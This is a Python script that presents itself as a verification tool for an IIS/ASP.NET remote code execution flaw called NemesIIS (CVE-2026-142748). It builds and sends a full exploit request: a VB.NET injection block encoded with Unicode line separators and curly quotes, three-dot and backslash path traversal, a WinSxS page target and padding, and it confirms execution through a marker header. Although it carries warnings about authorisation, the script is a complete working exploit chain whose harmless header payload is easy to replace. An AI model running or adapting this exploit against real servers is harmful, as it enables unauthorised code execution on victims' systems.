#!/usr/bin/env python3
"""
nemesiis_verify.py -- active exploit verification for CVE-2026-142748 (NemesIIS).

    *** THIS SCRIPT SENDS THE ACTUAL EXPLOIT PAYLOAD. ***
    Run only against systems you own and are authorised to test.

Sends the writeup's one-shot RCE as a single GET request and checks whether
the response contains proof of server-side code execution: a custom HTTP
header (X-Marker by default) whose value matches the unique token this script
generated or the operator supplied with --marker.

Usage:

  python3 nemesiis_verify.py <target>
  python3 nemesiis_verify.py https://10.0.0.5:8443 --marker my-unique-id
  python3 nemesiis_verify.py 10.0.0.5 --dry-run
  python3 nemesiis_verify.py 10.0.0.5 --winsxs-component <other_component_dir>

Verdicts:

  VULNERABLE       The response contains the marker header with the exact
                   value. This is definitive proof of remote code execution.
                   Exit code 1.

  NOT_CONFIRMED    The marker header is absent or has a different value.
                   This does NOT prove the host is patched -- the WinSxS
                   component path varies between Windows builds, the
                   target framework may not be in the vulnerable config,
                   or the padding length may need adjustment. Try
                   --winsxs-component or --padding if unsure.
                   Exit code 0.

  ERROR            Network or TLS failure.  Exit code 2.

Limitations:

  * The WinSxS component directory name changes across Windows builds.
    The default is the one from the public writeup.  If the target runs
    a different build, the page does not exist and exploitation fails
    silently.  Use Get-NemesIISHostState.ps1 to enumerate WinSxS
    candidates on the host, then pass the right one here.

  * The app must be in the legacy-path-handling configuration
    (httpRuntime targetFramework < 4.6.2 or unset) and the default.aspx
    at the WinSxS path must be VB.NET or have no Language declaration.

  * A single negative result is not proof of safety.

Reference: https://www.slcyber.io/research/nemesiis-writeup
"""

from __future__ import annotations

import argparse
import hashlib
import http.client
import ipaddress
import ssl
import sys
import uuid
from urllib.parse import quote, urlsplit

UA = "nemesiis-verify/1.0 (authorised exploit verification)"

# Default WinSxS component from the public writeup.
DEFAULT_WINSXS = (
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_"
    "4.0.15920.100_none_e62aa92153a1f37b"
)

COLOUR_RED = "\033[1;31m"
COLOUR_GREEN = "\033[0;32m"
COLOUR_YELLOW = "\033[1;33m"
COLOUR_CYAN = "\033[0;36m"
RESET = "\033[0m"


def _c(colour: str, text: str) -> str:
    return f"{colour}{text}{RESET}" if sys.stdout.isatty() else text


def is_ip_literal(host: str) -> bool:
    try:
        ipaddress.ip_address(host.strip("[]"))
        return True
    except ValueError:
        return False


def parse_target(raw: str):
    """Parse target into (scheme|None, host, port|None)."""
    raw = raw.strip()
    if not raw:
        raise ValueError("empty target")
    if "://" in raw:
        parts = urlsplit(raw)
        if parts.scheme not in ("http", "https"):
            raise ValueError(f"unsupported scheme: {parts.scheme}")
        if not parts.hostname:
            raise ValueError("no host in URL")
        host = f"[{parts.hostname}]" if ":" in parts.hostname else parts.hostname
        return parts.scheme, host, parts.port
    if raw.startswith("["):
        close = raw.find("]")
        if close == -1:
            raise ValueError("unterminated IPv6 literal")
        host = raw[: close + 1]
        rest = raw[close + 1:]
        port = int(rest[1:]) if rest.startswith(":") else None
        return None, host, port
    if raw.count(":") == 1:
        host, _, port_s = raw.partition(":")
        return None, host, int(port_s)
    if raw.count(":") > 1:
        return None, f"[{raw}]", None
    return None, raw, None


def host_header(scheme: str, host: str, port: int) -> str:
    default = 443 if scheme == "https" else 80
    return host if port == default else f"{host}:{port}"


# ---------------------------------------------------------------------------
# Payload construction
# ---------------------------------------------------------------------------

# Unicode code points used in the exploit:
#   U+2028  LINE SEPARATOR  -- statement separator in the injected VB.NET
#   U+201C  LEFT DOUBLE QUOTATION MARK   -- string delimiter (Gadget C)
#   U+201D  RIGHT DOUBLE QUOTATION MARK  -- string delimiter (Gadget C)
#
# These are percent-encoded as UTF-8 in the URL.

SEP = "%E2%80%A8"       # U+2028
LQ  = "%E2%80%9C"       # U+201C  "
RQ  = "%E2%80%9D"       # U+201D  "


def _enc(text: str) -> str:
    """Percent-encode a VB.NET fragment for use in a URL path.

    Leaves A-Z a-z 0-9 and a few safe punctuation unencoded; encodes
    everything else including spaces, #, =, (, ), etc.
    """
    return quote(text, safe="ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-._~")


def build_payload_path(marker: str, winsxs: str, padding: int) -> str:
    """Construct the exploit URL path.

    Structure (from the public writeup's TL;DR):
      /(X(A))/<vb_block>/<traversal>/<winsxs_target>/default.aspx/<pad>/..?\\..\\..\\..\\..\\..\\..\\..?x

    The VB.NET block injects code into the compiled .aspx page that sets
    a custom response header to the marker value, then ends the response.
    """
    # -- VB.NET injection block --
    # The leading fragment closes the context the injection lands in.
    # Then the #If / End Sub / Shared Sub New pattern hijacks the class
    # constructor so the payload runs on first compilation.
    vb_lines = [
        f":{RQ},1)",                                              # close injected context
        f"{SEP}{_enc('#If P=0 Then')}",
        f"{SEP}{_enc('End Sub')}",
        f"{SEP}{_enc('Shared Sub New')}",
        f"{SEP}{_enc('Dim r=HttpContext.Current.Response')}",
        f"{SEP}r.Headers({LQ}X-Marker{RQ})={LQ}{_enc(marker)}{RQ}",
        f"{SEP}r.End",
        f"{SEP}{_enc('End Sub')}",
        f"{SEP}{_enc('Sub R(__ctrl)')}",
        f"{SEP}{_enc('#Const P=1')}",
        f"{SEP}{_enc('#If P=0 Then')}",
        f"{SEP}{_enc(chr(39))}",                                  # trailing apostrophe (comment)
    ]
    vb_block = "".join(vb_lines)

    # -- Gadget A: three-dot traversal (eight segments) --
    traversal = "/.../" * 8

    # -- WinSxS target --
    target = f"Windows/WinSxS/{winsxs}/default.aspx"

    # -- Padding to push the physical path past 260 characters --
    pad = "s" * padding

    # -- Gadget B: stale-pointer backslash traversal --
    # /..? starts the query-string trick; \..\ segments follow.
    backslash = r"/..?\..\..\..\..\..\..\..?x"

    path = f"/(X(A))/{vb_block}{traversal}{target}/{pad}{backslash}"
    return path


# ---------------------------------------------------------------------------
# HTTP request
# ---------------------------------------------------------------------------

def send_exploit(scheme: str, host: str, port: int, path: str,
                 timeout: float, verify_tls: bool) -> dict:
    """Send the exploit GET and return status + headers."""
    bare = host.strip("[]")
    if scheme == "https":
        ctx = ssl.create_default_context()
        if not verify_tls:
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
        kwargs = {"context": ctx, "timeout": timeout}
        if not is_ip_literal(bare):
            kwargs["server_hostname"] = bare
        conn = http.client.HTTPSConnection(host, port, **kwargs)
    else:
        conn = http.client.HTTPConnection(host, port, timeout=timeout)

    try:
        conn.putrequest("GET", path, skip_host=True, skip_accept_encoding=True)
        conn.putheader("Host", host_header(scheme, host, port))
        conn.putheader("User-Agent", UA)
        conn.putheader("Accept", "*/*")
        conn.putheader("Accept-Encoding", "identity")
        conn.putheader("Connection", "close")
        conn.endheaders()

        resp = conn.getresponse()
        body = resp.read(8192)
        headers = {k.lower(): v for k, v in resp.getheaders()}
        return {
            "status": resp.status,
            "headers": headers,
            "body_len": len(body),
        }
    finally:
        try:
            conn.close()
        except Exception:
            pass


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------

def main(argv=None) -> int:
    ap = argparse.ArgumentParser(
        description=(
            "NemesIIS / CVE-2026-142748 active exploit verification.\n"
            "Sends the actual RCE payload and checks for proof of code execution.\n"
            "Run ONLY against systems you own and are authorised to test."
        ),
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    ap.add_argument("target", help="URL or host[:port] to test")
    ap.add_argument("--marker", default=None,
                    help="custom X-Marker value (default: random UUID4)")
    ap.add_argument("--winsxs-component", default=DEFAULT_WINSXS,
                    help="WinSxS component directory name (varies by Windows build)")
    ap.add_argument("--padding", type=int, default=250,
                    help="length of the 's' padding run (default 250)")
    ap.add_argument("--timeout", type=float, default=15.0)
    ap.add_argument("--verify-tls", action="store_true",
                    help="verify TLS certificates (default: skip verification)")
    ap.add_argument("--dry-run", action="store_true",
                    help="print the full request without sending it")
    args = ap.parse_args(argv)

    marker = args.marker or str(uuid.uuid4())

    try:
        scheme, host, port = parse_target(args.target)
    except ValueError as exc:
        print(f"bad target: {exc}", file=sys.stderr)
        return 2

    # Resolve scheme and port.
    if scheme and port:
        pass
    elif scheme:
        port = 443 if scheme == "https" else 80
    elif port:
        scheme = "https" if port in (443, 8443) else "http"
    else:
        scheme, port = "https", 443

    path = build_payload_path(marker, args.winsxs_component, args.padding)

    print("NemesIIS exploit verification -- CVE-2026-142748")
    print(_c(COLOUR_YELLOW,
             "*** THIS SENDS THE ACTUAL EXPLOIT. Use only on systems you own. ***"))
    print(f"Target : {scheme}://{host}:{port}")
    print(f"Marker : {marker}")
    print(f"WinSxS : {args.winsxs_component}")
    print(f"Path   : {len(path)} characters")

    if args.dry_run:
        print(f"\n{_c(COLOUR_CYAN, '-- dry run: request that would be sent --')}")
        print(f"GET {path} HTTP/1.1")
        print(f"Host: {host_header(scheme, host, port)}")
        print(f"User-Agent: {UA}")
        print("Accept: */*")
        print("Accept-Encoding: identity")
        print("Connection: close")
        print(f"\n(not sent; {len(path)} byte path, marker={marker})")
        return 0

    print("Sending...\n")

    try:
        result = send_exploit(scheme, host, port, path, args.timeout,
                              args.verify_tls)
    except Exception as exc:
        print(_c(COLOUR_YELLOW, f"ERROR: {type(exc).__name__}: {exc}"))
        return 2

    print(f"HTTP {result['status']}")
    # Show relevant response headers.
    for hdr in ("x-marker", "server", "x-aspnet-version", "x-powered-by",
                "content-length", "content-type"):
        val = result["headers"].get(hdr)
        if val:
            print(f"  {hdr}: {val}")

    got_marker = result["headers"].get("x-marker", "")

    if got_marker == marker:
        print(f"\n{_c(COLOUR_RED, 'VULNERABLE')} -- X-Marker header matches: "
              f"remote code execution confirmed.")
        print(f"  Marker sent : {marker}")
        print(f"  Marker recv : {got_marker}")
        return 1
    elif got_marker:
        print(f"\n{_c(COLOUR_YELLOW, 'UNEXPECTED')} -- X-Marker header present "
              f"but value differs.")
        print(f"  Marker sent : {marker}")
        print(f"  Marker recv : {got_marker}")
        print("This may indicate a stale compiled page from a previous test.")
        return 1
    else:
        print(f"\n{_c(COLOUR_GREEN, 'NOT_CONFIRMED')} -- X-Marker header absent.")
        print("This does NOT prove the host is patched. Possible reasons:")
        print("  - The WinSxS component path does not exist on this Windows build")
        print("  - The app's httpRuntime targetFramework >= 4.6.2")
        print("  - The host is actually patched")
        print("  - Network or WAF interference")
        print("Run Get-NemesIISHostState.ps1 on the host for the authoritative answer.")
        return 0


if __name__ == "__main__":
    sys.exit(main())
